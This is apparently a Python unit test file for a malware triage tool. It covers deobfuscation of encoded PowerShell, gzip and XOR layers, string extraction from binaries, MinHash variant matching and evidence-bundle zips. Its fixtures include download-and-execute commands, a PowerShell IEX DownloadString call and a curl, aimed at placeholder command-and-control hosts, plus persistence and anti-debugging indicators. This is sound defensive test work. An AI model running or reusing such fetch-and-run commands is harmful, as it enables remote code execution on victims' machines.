"""Unit tests for offline forensics (deobfuscator, categorized strings, MinHash) and Evidence Bundles."""

import base64
import gzip
import io
import tempfile
import unittest
import zipfile
from pathlib import Path

from triagetool.analyzers.forensics import (
    compute_minhash,
    deobfuscate_layers,
    extract_categorized_strings,
    minhash_similarity,
)
from triagetool.config import RuntimeConfig
from triagetool.evidence import build_case_evidence_zip, build_scan_evidence_zip
from triagetool.pipeline import triage_bytes
from triagetool.storage import HistoryStore


class TestOfflineForensicsAndEvidence(unittest.TestCase):
    def test_multi_layer_deobfuscation_ps_gzip_charcode_and_xor(self):
        # PowerShell -EncodedCommand wrapping a URL
        inner_ps = "IEX (New-Object Net.WebClient).DownloadString('http://c2.example.invalid/s.ps1')"
        ps_b64 = base64.b64encode(inner_ps.encode("utf-16le")).decode("ascii")
        # Gzip + Base64
        gz_b64 = base64.b64encode(gzip.compress(b"curl http://drop.example.invalid/bin")).decode("ascii")
        # Single-byte XOR (key 0x42) inside base64
        xor_plain = b"powershell -nop http://xor-c2.example.invalid/a"
        xor_b64 = base64.b64encode(bytes(b ^ 0x42 for b in xor_plain)).decode("ascii")

        script = f"powershell -enc {ps_b64}\n# {gz_b64}\n# {xor_b64}\n"
        layers = deobfuscate_layers(script)
        methods = {l["method"] for l in layers}
        joined = "\n".join(l["preview"] for l in layers)

        self.assertIn("powershell_encoded_command", methods)
        self.assertIn("gzip_base64", methods)
        self.assertIn("base64_xor_0x42", methods)
        self.assertIn("http://c2.example.invalid/s.ps1", joined)
        self.assertIn("http://drop.example.invalid/bin", joined)
        self.assertIn("http://xor-c2.example.invalid/a", joined)

    def test_categorized_binary_strings_ascii_and_utf16le(self):
        blob = (
            b"\x7fELF" + b"\x00" * 32
            + b"http://198.51.100.42/stage\x00"
            + b"HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\x00"
            + "IsDebuggerPresent".encode("utf-16le") + b"\x00\x00"
            + b"bc1qw508d6qejxtdg4y5r3zarvary0c5xw7kv8f3t4\x00"
        )
        res = extract_categorized_strings(blob)
        cats = res["categories"]
        self.assertGreaterEqual(res["utf16_count"], 1)
        self.assertIn("urls_and_ips", cats)
        self.assertIn("registry_keys", cats)
        self.assertIn("anti_vm_debug", cats)
        self.assertIn("crypto_wallets", cats)

    def test_minhash_offline_variant_clustering_triggers_signal(self):
        lines = [f"echo stage_{i:02d}_worker_module_alpha_{i * 17:04d}_ready" for i in range(25)]
        base_payload = ("#!/bin/sh\n" + "\n".join(lines) + "\n").encode("ascii")
        variant_payload = base_payload + b"# minor recompile tweak 99\n"
        s1 = compute_minhash(base_payload)
        s2 = compute_minhash(variant_payload)
        self.assertGreaterEqual(minhash_similarity(s1, s2), 0.80)

        with tempfile.TemporaryDirectory() as td:
            db = Path(td) / "sim.db"
            st = HistoryStore(db)
            st.record_scan({
                "artifact_id": "sha256:" + "a" * 64,
                "display_name": "orig_bot.sh",
                "artifact_type": "script",
                "risk_score": 9.2,
                "confidence": 0.9,
                "verdict": "MALICIOUS",
                "metadata": {"sha256": "a" * 64, "forensics": {"minhash": s1}},
            })
            cfg = RuntimeConfig(online=False, cache_path=db)
            res = triage_bytes(variant_payload, filename="variant_bot.sh", cfg=cfg)
            self.assertTrue(any("Malware Variant Match" in s.title for s in res.signals))
            self.assertTrue(res.metadata["forensics"]["similar_samples"])

    def test_evidence_bundle_zip_and_manifest(self):
        rd = {
            "artifact_id": "sha256:" + "c" * 64,
            "artifact_type": "script",
            "display_name": "stage.ps1",
            "risk_score": 8.2,
            "confidence": 0.85,
            "verdict": "HIGH_RISK",
            "confidence_label": "HIGH",
            "recommended_action": "QUARANTINE_AND_REVIEW",
            "signals": [],
            "metadata": {"sha256": "c" * 64},
            "children": [],
        }
        zbytes, zname = build_scan_evidence_zip(rd)
        self.assertTrue(zname.endswith("_evidence.zip"))
        with zipfile.ZipFile(io.BytesIO(zbytes)) as zf:
            names = set(zf.namelist())
            self.assertIn("MANIFEST.txt", names)
            self.assertIn("report.html", names)
            self.assertIn("report.json", names)
            self.assertIn("iocs.stix.json", names)
            manifest_txt = zf.read("MANIFEST.txt").decode("utf-8")
            self.assertIn("report.json", manifest_txt)

        case_zbytes, _ = build_case_evidence_zip({
            "id": 7,
            "title": "Test IR Case",
            "status": "CONTAINED",
            "severity": "HIGH",
            "notes": "Contained cleanly.",
            "scans": [{"display_name": "stage.ps1", "report": rd}],
        })
        with zipfile.ZipFile(io.BytesIO(case_zbytes)) as zf:
            names = set(zf.namelist())
            self.assertIn("case_brief.html", names)
            self.assertIn("MANIFEST.txt", names)
            self.assertTrue(any(n.endswith("report.json") for n in names))


if __name__ == "__main__":
    unittest.main()
